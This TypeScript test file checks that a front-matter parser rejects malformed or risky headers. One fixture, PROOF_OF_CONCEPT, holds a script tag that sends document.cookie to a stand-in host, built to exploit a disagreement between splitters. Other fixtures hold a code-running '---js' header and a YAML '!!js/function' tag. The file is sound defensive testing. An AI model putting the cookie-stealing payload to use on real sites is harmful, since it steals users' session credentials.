import { describe, expect, it } from "bun:test";
import { readFrontMatter } from "./front-matter";

// Production (gray-matter) ends the header at the first line that starts with ---, so on this file the
// <script> line is body there and YAML for any splitter that wants a line that is exactly ---.
const PROOF_OF_CONCEPT = `---
title: "Tips"
author: "Harry Viennot"
---<script>new Image().src='//x.example/?'+document.cookie</script>: x
---

Normal body.
`;

describe("readFrontMatter", () => {
  it("reads a YAML header and gives the body with the line it starts on", () => {
    const result = readFrontMatter('---\ntitle: "A post"\ntags: [one, two]\nfaqs:\n  - question: "Q?"\n    answer: "A."\n---\n\nBody.\n');

    expect(result).toEqual({
      data: { title: "A post", tags: ["one", "two"], faqs: [{ question: "Q?", answer: "A." }] },
      body: "\nBody.\n",
      bodyLine: 8,
    });
  });

  it.each([
    ["a language on the opening line", "---js\n(globalThis.__ran = true, {})\n---\nBody\n"],
    ["a space after the opening dashes", "--- \ntitle: a\n---\nBody\n"],
    ["a byte order mark", "\uFEFF---\ntitle: a\n---\nBody\n"],
    ["a blank line before the header", "\n---\ntitle: a\n---\nBody\n"],
    ["a Windows line ending", "---\r\ntitle: a\r\n---\r\nBody\r\n"],
    ["no closing line", "---\ntitle: a\nBody\n"],
    ["a header that is a list", "---\n- a\n- b\n---\nBody\n"],
    ["an empty header", "---\n---\nBody\n"],
    ["YAML that does not parse", "---\ntitle: [unclosed\n---\nBody\n"],
    ["a repeated key", "---\ntitle: a\ntitle: b\n---\nBody\n"],
    ["a JavaScript tag", '---\ntitle: !!js/function "function(){}"\n---\nBody\n'],
    ["no header at all", "Just a body.\n"],
    ["a line of the header that starts with --- and is not the closing fence", PROOF_OF_CONCEPT],
    ["a closing fence with text after it", "---\ntitle: a\n---x\n\nBody\n"],
  ])("refuses %s", (_case, source) => {
    expect(readFrontMatter(source)).toEqual({ problem: expect.any(String) });
  });
});
